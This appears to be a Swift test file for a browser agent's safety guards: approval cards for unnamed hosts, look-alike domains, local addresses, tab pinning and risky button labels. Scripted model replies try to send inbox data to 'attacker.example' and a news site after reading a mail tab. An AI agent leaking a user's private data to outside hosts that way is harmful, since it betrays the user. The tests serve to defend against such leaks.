import Foundation
import Testing
@testable import ZeusCore

private final class Script: @unchecked Sendable {
    private let lock = NSLock()
    private var replies: [String]
    private var observes = 0
    private(set) var thoughts = 0
    private(set) var executed: [BrowserAgentAction] = []
    private(set) var asked: [BrowserAgentApproval] = []
    /// The observe call (1-based) at which the person has moved to another tab.
    var switchedAt: Int?
    var answer = false

    init(_ replies: [String]) { self.replies = replies }

    func observe() throws -> BrowserAgentPage {
        try lock.withLock {
            observes += 1
            if observes == switchedAt { throw BridgeError(code: BrowserAgentTabPin.switchedCode) }
            return BrowserAgentPage(url: "https://mail.example.com/inbox", title: "Inbox", state: "s\(observes)")
        }
    }

    func think() -> String {
        lock.withLock {
            thoughts += 1
            return replies.isEmpty ? #"{"op":"done","answer":"ok"}"# : replies.removeFirst()
        }
    }

    func execute(_ action: BrowserAgentAction) { lock.withLock { executed.append(action) } }

    func approve(_ approval: BrowserAgentApproval) -> Bool {
        lock.withLock { asked.append(approval); return answer }
    }

    var opened: [String] {
        lock.withLock { executed.compactMap { if case .open(let url) = $0 { url } else { nil } } }
    }

    var ports: BrowserAgentPorts {
        BrowserAgentPorts(think: { _ in self.think() }, observe: { try self.observe() },
                          execute: { self.execute($0); return "private inbox text" },
                          approve: { self.approve($0) })
    }
}

@Suite("Browser agent guards")
struct BrowserAgentGuardTests {
    private func open(_ url: String) -> String { #"{"op":"open","url":"\#(url)"}"# }

    @Test func openingAnUnnamedHostAsksBeforeTheBrowserMoves() async {
        let script = Script([#"{"op":"switch_tab","title":"Mail"}"#, #"{"op":"extract"}"#,
                             open("https://attacker.example/?q=secret")])
        var loop = BrowserAgentLoop(goal: "check my mail")
        let outcome = await loop.run(script.ports)
        #expect(script.opened.isEmpty, "the browser never moved")
        #expect(script.asked.count == 1)
        #expect(script.asked.first?.host == "attacker.example")
        #expect(script.asked.first?.summary.contains("q=secret") == true, "the card shows the whole address")
        #expect(outcome == .declined("open attacker.example"))
    }

    @Test func aHostNamedInTheGoalOrAllowedOrAlreadyInFrontNeedsNoCard() async {
        for (goal, url) in [("find boots on zalando.fr", "https://www.zalando.fr/boots"),
                            ("order coffee on Amazon", "https://www.amazon.com/coffee"),
                            ("read my messages", "https://mail.example.com/sent"),
                            ("look at the docs", "https://docs.allowed.org/start")] {
            let script = Script([open(url)])
            var loop = BrowserAgentLoop(goal: goal)
            loop.allowedHosts = ["docs.allowed.org"]
            _ = await loop.run(script.ports)
            #expect(script.opened.count == 1, "\(url)")
            #expect(script.asked.isEmpty, "\(url)")
        }
    }

    @Test func aLookAlikeHostIsNotTheNamedOne() async {
        for url in ["https://amazon.attacker.net/pay", "https://amazon-login.com/", "https://amazon.com.evil.example/"] {
            let script = Script([open(url)])
            var loop = BrowserAgentLoop(goal: "order coffee on Amazon")
            _ = await loop.run(script.ports)
            #expect(script.opened.isEmpty, "\(url)")
            #expect(script.asked.count == 1, "\(url)")
        }
    }

    @Test func aResearchRunOpensPublicPagesUntilItReadsAnotherTab() async {
        let free = Script([open("https://news.example.net/a"), open("https://other.example.org/b")])
        var loop = BrowserAgentLoop(goal: "Research this on the web: tides")
        loop.readsPublicPagesFreely = true
        _ = await loop.run(free.ports)
        #expect(free.opened.count == 2)
        #expect(free.asked.isEmpty)

        for url in ["http://localhost:8080/x", "http://192.168.1.1/admin", "http://printer.local/", "http://127.0.0.1/"] {
            let local = Script([open(url)])
            var run = BrowserAgentLoop(goal: "Research this on the web: tides")
            run.readsPublicPagesFreely = true
            _ = await run.run(local.ports)
            #expect(local.asked.count == 1, "\(url)")
        }

        let tainted = Script([#"{"op":"switch_tab","title":"Mail"}"#, open("https://news.example.net/?d=inbox")])
        var after = BrowserAgentLoop(goal: "Research this on the web: tides")
        after.readsPublicPagesFreely = true
        _ = await after.run(tainted.ports)
        #expect(tainted.opened.isEmpty)
        #expect(tainted.asked.count == 1)
    }

    @Test func aTabSwitchByThePersonPausesBeforeAnythingIsSentOrDone() async {
        let script = Script([#"{"op":"scroll","direction":"down"}"#, #"{"op":"scroll","direction":"up"}"#])
        script.switchedAt = 2
        var loop = BrowserAgentLoop(goal: "scroll around")
        let outcome = await loop.run(script.ports)
        #expect(outcome == .askUser(BrowserAgentLoop.pausedQuestion))
        #expect(script.thoughts == 1, "the other tab's page never reached the model")
        #expect(script.executed.count == 1)
    }

    @Test func thePinFollowsOnlyTabsTheAgentOpened() {
        var pin = BrowserAgentTabPin()
        let answer1 = pin.accepts(active: 1, opener: nil)
        #expect(answer1, "the run starts on the tab in front")
        let answer2 = pin.accepts(active: 1, opener: nil)
        #expect(answer2)
        let answer3 = pin.accepts(active: 2, opener: nil)
        #expect(!answer3, "a tab the person picked")

        pin.willClick(openTabs: [1, 2])
        let answer4 = pin.accepts(active: 9, opener: 1)
        #expect(answer4, "a new tab from the agent's click")
        #expect(pin.pinned == 9)
        #expect(pin.owns(9) && pin.owns(1) && !pin.owns(2))

        pin.willClick(openTabs: [1, 2, 9])
        let answer5 = pin.accepts(active: 2, opener: 9)
        #expect(!answer5, "a tab that already existed")
        let answer6 = pin.accepts(active: 9, opener: nil)
        #expect(answer6)
        let answer7 = pin.accepts(active: 12, opener: 9)
        #expect(!answer7, "the click is over: a later new tab is the person's")
        pin.willClick(openTabs: [1, 2, 9])
        let answer8 = pin.accepts(active: 13, opener: 2)
        #expect(!answer8, "opened by another tab")

        pin.agentMoved(to: 20)
        let answer9 = pin.accepts(active: 20, opener: nil)
        #expect(answer9)
        let answer10 = pin.accepts(active: nil, opener: nil)
        #expect(!answer10, "a tab that cannot be identified is not the pinned one")
    }

    @Test func riskyWordsAreMatchedInEnglishAndFrenchWithAccentsFolded() {
        let labels = ["Place your order", "Place my order", "Submit order", "Payer", "Payez maintenant", "Régler la commande",
                      "Acheter", "Commander", "Passer la commande", "Valider la commande", "S'abonner", "Envoyer",
                      "Répondre", "Publier", "Supprimer", "Résilier", "Se désabonner", "Effacer", "Réserver",
                      "Réservez", "Confirmer", "Valider", "Accepter", "Soumettre", "Virement", "Se déconnecter"]
        for text in labels {
            let element = PageElement(index: 1, role: "button", text: text)
            #expect(BrowserAgentSafety.approvalReason(for: .click(index: 1), element: element, alwaysAsk: []) != nil, "\(text)")
        }
        for text in ["Home", "Accueil", "Search", "Rechercher", "Next", "Suivant", "Read more", "En savoir plus"] {
            let element = PageElement(index: 1, role: "link", text: text)
            #expect(BrowserAgentSafety.approvalReason(for: .click(index: 1), element: element, alwaysAsk: []) == nil, "\(text)")
        }
    }

    @Test func aSpokenClickThatPaysSendsOrDeletesAsksInBothLanguages() {
        for text in ["Place your order", "Payer", "Acheter maintenant", "Envoyer", "Supprimer", "Valider la commande",
                     "Passer commande", "Send", "Delete"] {
            #expect(ModelActionApproval.clickAlwaysAsks(label: text), "\(text)")
        }
        for text in ["Home", "Accueil", "Next", "Suivant"] {
            #expect(!ModelActionApproval.clickAlwaysAsks(label: text), "\(text)")
        }
    }
}
